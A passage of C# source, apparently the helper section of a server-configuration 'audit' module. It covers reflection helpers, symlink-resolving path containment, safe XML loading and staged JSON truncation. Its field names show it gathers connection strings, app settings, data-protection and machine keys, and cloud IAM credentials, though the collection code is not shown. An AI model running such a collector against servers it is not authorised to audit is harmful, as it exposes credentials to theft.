        return ResolveType("System.Web.Configuration.WebConfigurationManager",
            "System.Web.Configuration.WebConfigurationManager, System.Web, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b03f5f7f11d50a3a",
            "System.Web.Configuration.WebConfigurationManager, System.Web, Version=2.0.0.0, Culture=neutral, PublicKeyToken=b03f5f7f11d50a3a");
    }

    private static Type ResolveConfigurationManagerType()
    {
        return ResolveType("System.Configuration.ConfigurationManager",
            "System.Configuration.ConfigurationManager, System.Configuration, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b03f5f7f11d50a3a",
            "System.Configuration.ConfigurationManager, System.Configuration, Version=2.0.0.0, Culture=neutral, PublicKeyToken=b03f5f7f11d50a3a");
    }

    private static Type ResolveType(string fullName, params string[] hints)
    {
        if (string.IsNullOrEmpty(fullName)) return null;
        try
        {
            Assembly[] assemblies = AppDomain.CurrentDomain.GetAssemblies();
            for (int i = 0; i < assemblies.Length; i++)
            {
                try
                {
                    Type t = assemblies[i].GetType(fullName, false);
                    if (t != null) return t;
                }
                catch { }
            }
        }
        catch { }

        try
        {
            Type t = Type.GetType(fullName, false);
            if (t != null) return t;
        }
        catch { }

        if (hints != null)
        {
            for (int i = 0; i < hints.Length; i++)
            {
                try
                {
                    Type t = Type.GetType(hints[i], false);
                    if (t != null) return t;
                }
                catch { }
            }
        }
        return null;
    }

    private static object ResolveServiceByTypeName(object services, string typeName)
    {
        Type t = ResolveType(typeName);
        if (t == null) return null;
        return ResolveServiceInstance(services, t);
    }

    private static object ResolveServiceInstance(object services, Type serviceType)
    {
        if (services == null || serviceType == null) return null;
        try
        {
            MethodInfo m = services.GetType().GetMethod(
                "GetService",
                BindingFlags.Instance | BindingFlags.Public,
                null,
                new Type[] { typeof(Type) },
                null);
            if (m != null) return m.Invoke(services, new object[] { serviceType });
        }
        catch { }
        return null;
    }

    private static object GetMember(object target, string name)
    {
        if (target == null || string.IsNullOrEmpty(name)) return null;
        Type type = target.GetType();
        for (Type cur = type; cur != null; cur = cur.BaseType)
        {
            PropertyInfo prop = cur.GetProperty(name, BindingFlags.Instance | BindingFlags.Public | BindingFlags.NonPublic | BindingFlags.DeclaredOnly);
            if (prop != null && prop.GetIndexParameters().Length == 0)
            {
                try { return prop.GetValue(target, null); }
                catch { }
            }
            FieldInfo field = cur.GetField(name, BindingFlags.Instance | BindingFlags.Public | BindingFlags.NonPublic | BindingFlags.DeclaredOnly);
            if (field != null)
            {
                try { return field.GetValue(target); }
                catch { }
            }
        }
        Type[] ifaces = type.GetInterfaces();
        for (int i = 0; i < ifaces.Length; i++)
        {
            PropertyInfo iprop = ifaces[i].GetProperty(name, BindingFlags.Instance | BindingFlags.Public | BindingFlags.NonPublic);
            if (iprop != null && iprop.GetIndexParameters().Length == 0)
            {
                try { return iprop.GetValue(target, null); }
                catch { }
            }
        }
        return null;
    }

    private static object GetStaticMember(Type type, string name)
    {
        if (type == null || string.IsNullOrEmpty(name)) return null;
        PropertyInfo prop = type.GetProperty(name, BindingFlags.Static | BindingFlags.Public | BindingFlags.NonPublic);
        if (prop != null && prop.GetIndexParameters().Length == 0)
        {
            try { return prop.GetValue(null, null); }
            catch { }
        }
        FieldInfo field = type.GetField(name, BindingFlags.Static | BindingFlags.Public | BindingFlags.NonPublic);
        if (field != null)
        {
            try { return field.GetValue(null); }
            catch { }
        }
        return null;
    }

    private static object InvokeMethod(object target, string name, params object[] callArgs)
    {
        if (target == null || string.IsNullOrEmpty(name)) return null;
        MethodInfo[] methods = target.GetType().GetMethods(BindingFlags.Instance | BindingFlags.Public | BindingFlags.NonPublic);
        for (int i = 0; i < methods.Length; i++)
        {
            MethodInfo m = methods[i];
            if (m.Name != name) continue;
            ParameterInfo[] ps = m.GetParameters();
            if (ps.Length != callArgs.Length) continue;
            try { return m.Invoke(target, callArgs); }
            catch { }
        }
        return null;
    }

    private static object InvokeStaticMethod(Type type, string name, params object[] callArgs)
    {
        if (type == null || string.IsNullOrEmpty(name)) return null;
        MethodInfo[] methods = type.GetMethods(BindingFlags.Static | BindingFlags.Public | BindingFlags.NonPublic);
        for (int i = 0; i < methods.Length; i++)
        {
            MethodInfo m = methods[i];
            if (m.Name != name) continue;
            ParameterInfo[] ps = m.GetParameters();
            if (ps.Length != callArgs.Length) continue;
            try { return m.Invoke(null, callArgs); }
            catch { }
        }
        return null;
    }

    private static object InvokeIndexer(object target, string key)
    {
        if (target == null) return null;
        PropertyInfo[] props = target.GetType().GetProperties(BindingFlags.Instance | BindingFlags.Public);
        for (int i = 0; i < props.Length; i++)
        {
            ParameterInfo[] idx = props[i].GetIndexParameters();
            if (idx.Length == 1 && idx[0].ParameterType == typeof(string))
            {
                try { return props[i].GetValue(target, new object[] { key }); }
                catch { }
            }
        }
        return null;
    }

    private static string MemberStr(object target, params string[] names)
    {
        for (int i = 0; i < names.Length; i++)
        {
            object v = GetMember(target, names[i]);
            if (v == null) continue;
            string s = Convert.ToString(v, CultureInfo.InvariantCulture);
            if (!string.IsNullOrEmpty(s)) return s;
        }
        return "";
    }

    private static bool MemberBool(object target, params string[] names)
    {
        for (int i = 0; i < names.Length; i++)
        {
            object v = GetMember(target, names[i]);
            if (v is bool) return (bool)v;
        }
        return false;
    }

    // ==================== Canonical Path & allowed_roots Containment ====================

    private static List<string> ParseAllowedRoots(string raw)
    {
        List<string> roots = new List<string>();
        if (string.IsNullOrEmpty(raw)) return roots;
        string[] parts = raw.Split(new char[] { '\r', '\n', ',', ';' }, StringSplitOptions.RemoveEmptyEntries);
        for (int i = 0; i < parts.Length; i++)
        {
            string t = parts[i].Trim();
            if (t.Length > 0) roots.Add(t);
        }
        return roots;
    }

    private static bool IsWithinAllowedRoots(string candidatePath, List<string> allowedRoots)
    {
        if (allowedRoots == null || allowedRoots.Count == 0) return true;
        if (string.IsNullOrEmpty(candidatePath)) return false;
        string resolved = ResolveCanonicalPath(candidatePath);
        if (string.IsNullOrEmpty(resolved)) return false;
        StringComparison cmp = Path.DirectorySeparatorChar == '\\' ? StringComparison.OrdinalIgnoreCase : StringComparison.Ordinal;
        string normTarget = TrimTrailingSep(resolved);
        for (int i = 0; i < allowedRoots.Count; i++)
        {
            string resolvedRoot = ResolveCanonicalPath(allowedRoots[i]);
            if (string.IsNullOrEmpty(resolvedRoot)) continue;
            string normRoot = TrimTrailingSep(resolvedRoot);
            if (string.Equals(normTarget, normRoot, cmp)) return true;
            string prefix = (normRoot == "/" || normRoot.EndsWith(Path.DirectorySeparatorChar.ToString()))
                ? normRoot
                : (normRoot + Path.DirectorySeparatorChar);
            if (normTarget.StartsWith(prefix, cmp)) return true;
        }
        return false;
    }

    private static bool HasControlChar(string s)
    {
        if (string.IsNullOrEmpty(s)) return false;
        for (int i = 0; i < s.Length; i++)
        {
            char c = s[i];
            if (c <= 0x1F || c == 0x7F) return true;
        }
        return false;
    }

    private static string ResolveCanonicalPath(string rawPath)
    {
        if (string.IsNullOrEmpty(rawPath)) return null;
        string trimmed = rawPath.Trim();
        if (trimmed.Length == 0 || HasControlChar(trimmed)) return null;

        string currentPath;
        try { currentPath = Path.GetFullPath(trimmed); }
        catch { return null; }

        const int MaxSymlinkHops = 40;
        for (int hops = 0; hops <= MaxSymlinkHops; hops++)
        {
            string root;
            try { root = Path.GetPathRoot(currentPath); }
            catch { return null; }
            if (string.IsNullOrEmpty(root)) return null;

            string rest = currentPath.Substring(root.Length);
            string[] segs = rest.Split(new char[] { Path.DirectorySeparatorChar, Path.AltDirectorySeparatorChar }, StringSplitOptions.RemoveEmptyEntries);
            string prefix = root;
            bool restarted = false;

            for (int i = 0; i < segs.Length; i++)
            {
                string next = Path.Combine(prefix, segs[i]);
                string linkTarget;
                bool isUnresolvedReparse;
                if (TryInspectLinkOrReparse(next, out linkTarget, out isUnresolvedReparse))
                {
                    if (isUnresolvedReparse || string.IsNullOrEmpty(linkTarget)) return null;
                    if (hops >= MaxSymlinkHops) return null;

                    string targetBase;
                    if (Path.DirectorySeparatorChar == '\\')
                    {
                        targetBase = IsWindowsRooted(linkTarget) ? linkTarget : Path.Combine(prefix, linkTarget);
                    }
                    else
                    {
                        targetBase = linkTarget.StartsWith("/", StringComparison.Ordinal) ? linkTarget : Path.Combine(prefix, linkTarget);
                    }

                    string rebuilt = targetBase;
                    for (int j = i + 1; j < segs.Length; j++) rebuilt = Path.Combine(rebuilt, segs[j]);
                    try { currentPath = Path.GetFullPath(rebuilt); }
                    catch { return null; }
                    restarted = true;
                    break;
                }
                prefix = next;
            }

            if (!restarted)
            {
                try { return Path.GetFullPath(prefix); }
                catch { return null; }
            }
        }
        return null;
    }

    private static bool IsWindowsRooted(string p)
    {
        if (string.IsNullOrEmpty(p)) return false;
        if (p.StartsWith(@"\\", StringComparison.Ordinal) || p.StartsWith("/", StringComparison.Ordinal)) return true;
        return p.Length >= 2 && char.IsLetter(p[0]) && p[1] == ':';
    }

    private static bool TryInspectLinkOrReparse(string fullPath, out string resolvedTarget, out bool unresolvedReparse)
    {
        resolvedTarget = null;
        unresolvedReparse = false;

        if (Path.DirectorySeparatorChar == '\\')
        {
#if NET8_MODERN
            try
            {
                FileSystemInfo info = Directory.Exists(fullPath)
                    ? (FileSystemInfo)new DirectoryInfo(fullPath)
                    : (FileSystemInfo)new FileInfo(fullPath);
                if (!string.IsNullOrEmpty(info.LinkTarget))
                {
                    resolvedTarget = info.LinkTarget;
                    return true;
                }
            }
            catch { }
#endif
            uint attrs = GetFileAttributesW(fullPath);
            if (attrs != 0xFFFFFFFFu && (attrs & 0x0400u) != 0)
            {
                string finalPath = GetWindowsFinalPath(fullPath);
                if (!string.IsNullOrEmpty(finalPath))
                {
                    resolvedTarget = finalPath;
                    return true;
                }
                unresolvedReparse = true;
                return true;
            }
            return false;
        }

#if NET8_MODERN
        try
        {
            FileSystemInfo info = Directory.Exists(fullPath)
                ? (FileSystemInfo)new DirectoryInfo(fullPath)
                : (FileSystemInfo)new FileInfo(fullPath);
            if (!string.IsNullOrEmpty(info.LinkTarget))
            {
                resolvedTarget = info.LinkTarget;
                return true;
            }
        }
        catch { }
#endif
        string posixTarget;
        if (TryPosixReadLink(fullPath, out posixTarget))
        {
            resolvedTarget = posixTarget;
            return true;
        }
        return false;
    }

    private static bool TryPosixReadLink(string path, out string target)
    {
        target = null;
        byte[] buf = new byte[4096];
        long n = -1;
        bool invoked = false;

        try
        {
            n = readlink_libc(path, buf, new IntPtr(buf.Length)).ToInt64();
            invoked = true;
        }
        catch (DllNotFoundException) { }
        catch (EntryPointNotFoundException) { }
        catch { }

        if (!invoked)
        {
            try
            {
                n = readlink_libc_so6(path, buf, new IntPtr(buf.Length)).ToInt64();
                invoked = true;
            }
            catch (DllNotFoundException) { }
            catch (EntryPointNotFoundException) { }
            catch { }
        }

        if (!invoked)
        {
            try
            {
                n = readlink_libsystem(path, buf, new IntPtr(buf.Length)).ToInt64();
                invoked = true;
            }
            catch (DllNotFoundException) { }
            catch (EntryPointNotFoundException) { }
            catch { }
        }

        if (!invoked || n < 0) return false;
        if (n >= buf.Length)
        {
            target = null;
            return true;
        }
        target = Encoding.UTF8.GetString(buf, 0, (int)n);
        return target.Length > 0;
    }

    private static string GetWindowsFinalPath(string existingPath)
    {
        IntPtr handle = IntPtr.Zero;
        try
        {
            handle = CreateFileW(existingPath, 0, 7u, IntPtr.Zero, 3u, 0x02000000u, IntPtr.Zero);
            if (handle == IntPtr.Zero || handle == new IntPtr(-1)) return null;
            StringBuilder sb = new StringBuilder(1024);
            uint n = GetFinalPathNameByHandleW(handle, sb, (uint)sb.Capacity, 0u);
            if (n == 0 || n >= sb.Capacity) return null;
            string raw = sb.ToString();
            if (raw.StartsWith(@"\\?\UNC\", StringComparison.OrdinalIgnoreCase))
                return @"\\" + raw.Substring(8);
            if (raw.StartsWith(@"\\?\", StringComparison.Ordinal))
                return raw.Substring(4);
            return raw;
        }
        catch { return null; }
        finally
        {
            if (handle != IntPtr.Zero && handle != new IntPtr(-1))
            {
                try { CloseHandle(handle); }
                catch { }
            }
        }
    }

    [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
    private static extern uint GetFileAttributesW(string lpFileName);

    [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
    private static extern IntPtr CreateFileW(string lpFileName, uint dwDesiredAccess, uint dwShareMode, IntPtr lpSecurityAttributes, uint dwCreationDisposition, uint dwFlagsAndAttributes, IntPtr hTemplateFile);

    [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
    private static extern uint GetFinalPathNameByHandleW(IntPtr hFile, StringBuilder lpszFilePath, uint cchFilePath, uint dwFlags);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool CloseHandle(IntPtr hObject);

    [DllImport("libc", EntryPoint = "readlink", CharSet = CharSet.Ansi, SetLastError = true)]
    private static extern IntPtr readlink_libc(string path, byte[] buf, IntPtr bufsiz);

    [DllImport("libc.so.6", EntryPoint = "readlink", CharSet = CharSet.Ansi, SetLastError = true)]
    private static extern IntPtr readlink_libc_so6(string path, byte[] buf, IntPtr bufsiz);

    [DllImport("libSystem.dylib", EntryPoint = "readlink", CharSet = CharSet.Ansi, SetLastError = true)]
    private static extern IntPtr readlink_libsystem(string path, byte[] buf, IntPtr bufsiz);

    private static string TrimTrailingSep(string p)
    {
        if (string.IsNullOrEmpty(p)) return "/";
        while (p.Length > 1 && (p.EndsWith("/") || p.EndsWith("\\")))
        {
            if (p.Length == 3 && p[1] == ':') break;
            p = p.Substring(0, p.Length - 1);
        }
        return p;
    }

    // ==================== XML, Budget Truncation & JSON Helpers ====================

    private static XmlDocument LoadXmlSafe(string path)
    {
        FileInfo fi = new FileInfo(path);
        if (fi.Length > MaxConfigFileBytes) return null;
        string content = File.ReadAllText(path, Encoding.UTF8);
        XmlDocument doc = new XmlDocument();
        doc.XmlResolver = null;
        doc.LoadXml(content);
        return doc;
    }

    private static string XmlAttr(XmlNode node, string name)
    {
        if (node == null || node.Attributes == null) return "";
        XmlAttribute attr = node.Attributes[name];
        return attr == null ? "" : (attr.Value ?? "");
    }

    private static string BuildXmlNodePath(XmlNode node)
    {
        if (node == null || node.NodeType != XmlNodeType.Element) return "";
        List<string> parts = new List<string>();
        for (XmlNode cur = node; cur != null && cur.NodeType == XmlNodeType.Element; cur = cur.ParentNode)
        {
            if (cur.Name == "configuration") break;
            parts.Insert(0, cur.Name);
        }
        return string.Join("/", parts.ToArray());
    }

    private static string SerializeWithinBudget(Dictionary<string, object> doc, out bool truncated)
    {
        truncated = false;
        string json = SerializeJson(doc);
        if (Encoding.UTF8.GetByteCount(json) <= MaxJsonBytes) return json;

        truncated = true;
        doc["truncated"] = true;

        // Stage 1: trim verbose secondary lists
        TrimSectionList(doc, "aspnetcore_config", "raw_overrides", 0);
        TrimSectionList(doc, "aspnetcore_config", "services", 64);
        TrimSectionList(doc, "data_protection", "key_files", 8);
        TrimDocList(doc, "warnings", 32);
        json = SerializeJson(doc);
        if (Encoding.UTF8.GetByteCount(json) <= MaxJsonBytes) return json;

        // Stage 2: cap entries, providers, protected_config dictionaries, and oversized cloud metadata
        TrimSectionList(doc, "aspnetcore_config", "entries", 256);
        TrimSectionList(doc, "aspnetcore_config", "providers", 32);
        TrimSectionList(doc, "protected_config", "providers", 32);
        TrimSectionDict(doc, "protected_config", "app_settings", 64, 2048);
        TrimSectionDict(doc, "protected_config", "connection_strings", 64, 2048);
        TruncateNestedString(doc, "cloud_k8s", "cloud", "iam_credentials_json", 16384);
        TruncateNestedString(doc, "cloud_k8s", "cloud", "instance_metadata", 16384);
        json = SerializeJson(doc);
        if (Encoding.UTF8.GetByteCount(json) <= MaxJsonBytes) return json;

        // Stage 3: tighter list/dict caps and per-item XML caps
        TrimSectionList(doc, "aspnetcore_config", "entries", 64);
        TrimSectionList(doc, "aspnetcore_config", "services", 0);
        TrimSectionList(doc, "data_protection", "key_files", 0);
        TrimSectionList(doc, "iis_config", "global_sites", 16);
        TrimSectionList(doc, "iis_config", "sites", 32);
        TrimSectionDict(doc, "protected_config", "app_settings", 16, 512);
        TrimSectionDict(doc, "protected_config", "connection_strings", 16, 512);
        TruncateNestedString(doc, "cloud_k8s", "cloud", "iam_credentials_json", 4096);
        TruncateNestedString(doc, "cloud_k8s", "cloud", "instance_metadata", 4096);
        TruncateListItemStrings(doc, "protected_config", "protected_sections", 4096);
        TruncateListItemStrings(doc, "data_protection", "keys", 4096);
        json = SerializeJson(doc);
        if (Encoding.UTF8.GetByteCount(json) <= MaxJsonBytes) return json;

        // Stage 4: aggressive caps
        TrimSectionList(doc, "aspnetcore_config", "entries", 16);
        TrimSectionList(doc, "protected_config", "protected_sections", 16);
        TrimSectionList(doc, "data_protection", "keys", 16);
        TrimSectionList(doc, "iis_config", "global_sites", 0);
        TrimSectionList(doc, "iis_config", "sites", 8);
        TrimSectionDict(doc, "protected_config", "app_settings", 0, 0);
        TrimSectionDict(doc, "protected_config", "connection_strings", 0, 0);
        TruncateNestedString(doc, "cloud_k8s", "cloud", "iam_credentials_json", 1024);
        TruncateNestedString(doc, "cloud_k8s", "cloud", "instance_metadata", 1024);
        json = SerializeJson(doc);
        if (Encoding.UTF8.GetByteCount(json) <= MaxJsonBytes) return json;

        // Stage 5: drop remaining collection payloads and iteratively halve largest string until <= MaxJsonBytes
        TrimSectionList(doc, "aspnetcore_config", "entries", 0);
        TrimSectionList(doc, "aspnetcore_config", "providers", 0);
        TrimSectionList(doc, "protected_config", "protected_sections", 0);
        TrimSectionList(doc, "protected_config", "providers", 0);
        TrimSectionList(doc, "protected_config", "rsa_containers", 0);
        TrimSectionList(doc, "data_protection", "keys", 0);
        TrimSectionList(doc, "iis_config", "sites", 0);
        TrimSectionList(doc, "iis_config", "application_pools", 0);
        TrimSectionList(doc, "iis_config", "global_application_pools", 0);
        TrimDocList(doc, "warnings", 0);
        json = SerializeJson(doc);

        for (int pass = 0; pass < 64 && Encoding.UTF8.GetByteCount(json) > MaxJsonBytes; pass++)
        {
            if (!ShrinkLargestString(doc)) break;
            json = SerializeJson(doc);
        }
        return json;
    }

    private static void TrimDocList(Dictionary<string, object> doc, string listKey, int keep)
    {
        if (doc == null || !doc.ContainsKey(listKey)) return;
        IList list = doc[listKey] as IList;
        if (list == null || list.Count <= keep) return;
        while (list.Count > keep) list.RemoveAt(list.Count - 1);
    }

    private static void TrimSectionList(Dictionary<string, object> doc, string sectionKey, string listKey, int keep)
    {
        if (!doc.ContainsKey(sectionKey)) return;
        Dictionary<string, object> sec = doc[sectionKey] as Dictionary<string, object>;
        if (sec == null || !sec.ContainsKey(listKey)) return;
        List<object> list = sec[listKey] as List<object>;
        if (list == null || list.Count <= keep) return;
        list.RemoveRange(keep, list.Count - keep);
    }

    private static void TrimSectionDict(Dictionary<string, object> doc, string sectionKey, string dictKey, int keep, int maxValLen)
    {
        if (!doc.ContainsKey(sectionKey)) return;
        Dictionary<string, object> sec = doc[sectionKey] as Dictionary<string, object>;
        if (sec == null || !sec.ContainsKey(dictKey)) return;
        Dictionary<string, object> dict = sec[dictKey] as Dictionary<string, object>;
        if (dict == null) return;
        if (keep <= 0)
        {
            dict.Clear();
            return;
        }
        List<string> keys = new List<string>(dict.Keys);
        for (int i = keep; i < keys.Count; i++) dict.Remove(keys[i]);
        if (maxValLen > 0)
        {
            int limit = Math.Min(keep, keys.Count);
            for (int i = 0; i < limit; i++)
            {
                string k = keys[i];
                string v = dict[k] as string;
                if (v != null && v.Length > maxValLen) dict[k] = v.Substring(0, maxValLen);
            }
        }
    }

    private static void TruncateNestedString(Dictionary<string, object> doc, string sectionKey, string subKey, string fieldKey, int maxLen)
    {
        if (!doc.ContainsKey(sectionKey)) return;
        Dictionary<string, object> sec = doc[sectionKey] as Dictionary<string, object>;
        if (sec == null || !sec.ContainsKey(subKey)) return;
        Dictionary<string, object> sub = sec[subKey] as Dictionary<string, object>;
        if (sub == null || !sub.ContainsKey(fieldKey)) return;
        string s = sub[fieldKey] as string;
        if (s != null && s.Length > maxLen) sub[fieldKey] = s.Substring(0, maxLen);
    }

    private static void TruncateListItemStrings(Dictionary<string, object> doc, string sectionKey, string listKey, int maxLen)
    {
        if (!doc.ContainsKey(sectionKey)) return;
        Dictionary<string, object> sec = doc[sectionKey] as Dictionary<string, object>;
        if (sec == null || !sec.ContainsKey(listKey)) return;
        List<object> list = sec[listKey] as List<object>;
        if (list == null) return;
        for (int i = 0; i < list.Count; i++)
        {
            Dictionary<string, object> item = list[i] as Dictionary<string, object>;
            if (item == null) continue;
            List<string> keys = new List<string>(item.Keys);
            for (int j = 0; j < keys.Count; j++)
            {
                string s = item[keys[j]] as string;
                if (s != null && s.Length > maxLen) item[keys[j]] = s.Substring(0, maxLen);
            }
        }
    }

    private static bool ShrinkLargestString(object node)
    {
        IDictionary bestDict = null;
        object bestDictKey = null;
        IList bestList = null;
        int bestListIdx = -1;
        int bestLen = 1;
        FindLargestString(node, ref bestDict, ref bestDictKey, ref bestList, ref bestListIdx, ref bestLen);
        if (bestLen <= 1) return false;
        if (bestDict != null)
        {
            string s = bestDict[bestDictKey] as string;
            if (s != null && s.Length > 1)
            {
                bestDict[bestDictKey] = s.Substring(0, s.Length / 2);
                return true;
            }
        }
        if (bestList != null && bestListIdx >= 0)
        {
            string s = bestList[bestListIdx] as string;
            if (s != null && s.Length > 1)
            {
                bestList[bestListIdx] = s.Substring(0, s.Length / 2);
                return true;
            }
        }
        return false;
    }

    private static void FindLargestString(
        object node,
        ref IDictionary bestDict,
        ref object bestDictKey,
        ref IList bestList,
        ref int bestListIdx,
        ref int bestLen)
    {
        IDictionary dict = node as IDictionary;
        if (dict != null)
        {
            foreach (DictionaryEntry de in dict)
            {
                string s = de.Value as string;
                if (s != null)
                {
                    if (s.Length > bestLen)
                    {
                        bestLen = s.Length;
                        bestDict = dict;
                        bestDictKey = de.Key;
                        bestList = null;
                        bestListIdx = -1;
                    }
                }
                else if (de.Value is IDictionary || de.Value is IList)
                {
                    FindLargestString(de.Value, ref bestDict, ref bestDictKey, ref bestList, ref bestListIdx, ref bestLen);
                }
            }
            return;
        }
        IList list = node as IList;
        if (list != null)
        {
            for (int i = 0; i < list.Count; i++)
            {
                string s = list[i] as string;
                if (s != null)
                {
                    if (s.Length > bestLen)
                    {
                        bestLen = s.Length;
                        bestDict = null;
                        bestDictKey = null;
                        bestList = list;
                        bestListIdx = i;
                    }
                }
                else if (list[i] is IDictionary || list[i] is IList)
                {
                    FindLargestString(list[i], ref bestDict, ref bestDictKey, ref bestList, ref bestListIdx, ref bestLen);
                }
            }
        }
    }

    private static string SerializeJson(object value)
    {
        StringBuilder sb = new StringBuilder(2048);
        WriteJsonValue(sb, value);
        return sb.ToString();
    }

    private static void WriteJsonValue(StringBuilder sb, object value)
    {
        if (value == null)
        {
            sb.Append("null");
            return;
        }
        string str = value as string;
        if (str != null)
        {
            WriteJsonString(sb, str);
            return;
        }
        if (value is bool)
        {
            sb.Append((bool)value ? "true" : "false");
            return;
        }
        if (value is int || value is long || value is double || value is float || value is decimal)
        {
            sb.Append(Convert.ToString(value, CultureInfo.InvariantCulture));
            return;
        }
        IDictionary dict = value as IDictionary;
        if (dict != null)
        {
            sb.Append('{');
            bool first = true;
            foreach (DictionaryEntry de in dict)
            {
                if (!first) sb.Append(',');
                first = false;
                WriteJsonString(sb, Convert.ToString(de.Key, CultureInfo.InvariantCulture) ?? "");
                sb.Append(':');
                WriteJsonValue(sb, de.Value);
            }
            sb.Append('}');
            return;
        }
        IEnumerable seq = value as IEnumerable;
        if (seq != null)
        {
            sb.Append('[');
            bool first = true;
            foreach (object item in seq)
            {
                if (!first) sb.Append(',');
                first = false;
                WriteJsonValue(sb, item);
            }
            sb.Append(']');
            return;
        }
        WriteJsonString(sb, Convert.ToString(value, CultureInfo.InvariantCulture) ?? "");
    }

    private static void WriteJsonString(StringBuilder sb, string s)
    {
        sb.Append('"');
        if (s != null)
        {
            for (int i = 0; i < s.Length; i++)
            {
                char c = s[i];
                if (c == '"') sb.Append("\\\"");
                else if (c == '\\') sb.Append("\\\\");
                else if (c == '\b') sb.Append("\\b");
                else if (c == '\f') sb.Append("\\f");
                else if (c == '\n') sb.Append("\\n");
                else if (c == '\r') sb.Append("\\r");
                else if (c == '\t') sb.Append("\\t");
                else if (c < 0x20) sb.Append("\\u").Append(((int)c).ToString("x4", CultureInfo.InvariantCulture));
                else sb.Append(c);
            }
        }
        sb.Append('"');
    }

    private static byte[] GzipBytes(byte[] src)
    {
        try
        {
            using (MemoryStream ms = new MemoryStream())
            {
                using (GZipStream gz = new GZipStream(ms, CompressionMode.Compress, true))
                {
                    gz.Write(src, 0, src.Length);
                }
                return ms.ToArray();
            }
        }
        catch { return null; }
    }

    // ==================== Misc Utility Helpers ====================

    private static string GetMachineKeysDirectory()
    {
        if (Path.DirectorySeparatorChar != '\\') return "";
        string baseDir = Environment.GetEnvironmentVariable("ALLUSERSPROFILE") ?? "";
        if (baseDir.Length == 0) baseDir = Environment.GetEnvironmentVariable("ProgramData") ?? "";
        if (baseDir.Length == 0) return "";
        return Path.Combine(baseDir, Path.Combine("Microsoft", Path.Combine("Crypto", Path.Combine("RSA", "MachineKeys"))));
    }

    private static bool CanListDirectory(string path)
    {
        try
        {
            if (!Directory.Exists(path)) return false;
            Directory.GetFiles(path);
            return true;
        }
        catch { return false; }
    }

    private static string SafeBaseDirectory()
    {
        try { return AppDomain.CurrentDomain.BaseDirectory ?? ""; }
        catch { return ""; }
    }

    private static string FormatTimestamp(object val)
    {
        if (val == null) return "";
        if (val is DateTimeOffset) return ((DateTimeOffset)val).UtcDateTime.ToString("yyyy-MM-ddTHH:mm:ssZ", CultureInfo.InvariantCulture);
        if (val is DateTime) return ((DateTime)val).ToUniversalTime().ToString("yyyy-MM-ddTHH:mm:ssZ", CultureInfo.InvariantCulture);
        return Convert.ToString(val, CultureInfo.InvariantCulture) ?? "";
    }

    private static string HexEncode(byte[] bytes)
    {
        if (bytes == null || bytes.Length == 0) return "";
        StringBuilder sb = new StringBuilder(bytes.Length * 2);
        for (int i = 0; i < bytes.Length; i++) sb.Append(bytes[i].ToString("x2", CultureInfo.InvariantCulture));
        return sb.ToString();
    }

    private static string FirstNonEmptyLine(string text)
    {
        if (string.IsNullOrEmpty(text)) return "";
        string[] lines = text.Split(new char[] { '\r', '\n' }, StringSplitOptions.RemoveEmptyEntries);
        for (int i = 0; i < lines.Length; i++)
        {
            string t = lines[i].Trim();
            if (t.Length > 0) return t;
        }
        return "";
    }

    private static bool ContainsOrdinalIgnoreCase(List<string> list, string target)
    {
        for (int i = 0; i < list.Count; i++)
            if (string.Equals(list[i], target, StringComparison.OrdinalIgnoreCase)) return true;
        return false;
    }

    private static long ElapsedMs(long startMs)
    {
        long now = DateTime.UtcNow.Ticks / TimeSpan.TicksPerMillisecond;
        return now > startMs ? (now - startMs) : 0;
    }

    private static int Clamp(int v, int lo, int hi) { return v < lo ? lo : (v > hi ? hi : v); }

    private static string ArgStr(IDictionary args, string key, string def)
    {
        if (args == null || !args.Contains(key) || args[key] == null) return def;
        object v = args[key];
        byte[] b = v as byte[];
        string s = b != null ? Encoding.UTF8.GetString(b) : Convert.ToString(v, CultureInfo.InvariantCulture);
        return string.IsNullOrEmpty(s) ? def : s;
    }

    private static bool ArgBool(IDictionary args, string key, bool def)
    {
        string raw = ArgStr(args, key, "").Trim();
        if (raw.Length == 0) return def;
        if (raw == "1" || string.Equals(raw, "true", StringComparison.OrdinalIgnoreCase) || string.Equals(raw, "yes", StringComparison.OrdinalIgnoreCase))
            return true;
        if (raw == "0" || string.Equals(raw, "false", StringComparison.OrdinalIgnoreCase) || string.Equals(raw, "no", StringComparison.OrdinalIgnoreCase))
            return false;
        return def;
    }

    private static int ArgInt(IDictionary args, string key, int def)
    {
        int parsed;
        return int.TryParse(ArgStr(args, key, "").Trim(), NumberStyles.Integer, CultureInfo.InvariantCulture, out parsed) ? parsed : def;
    }

    private static void PutStr(IDictionary map, bool bin, string key, string val)
    {
        if (bin) map[key] = Encoding.UTF8.GetBytes(val ?? "");
        else map[key] = val ?? "";
    }

    private static void EmitError(IDictionary map, bool bin, string code, string msg)
    {
        PutStr(map, bin, "ok", "0");
        PutStr(map, bin, "error_code", string.IsNullOrEmpty(code) ? "audit_failed" : code);
        PutStr(map, bin, "error_message", string.IsNullOrEmpty(msg) ? code : msg);
    }

    private static string DescribeException(Exception ex)
    {
        if (ex == null) return "unknown error";
        if (ex is TargetInvocationException && ex.InnerException != null) ex = ex.InnerException;
        return ex.GetType().Name + ": " + ex.Message;
    }
}
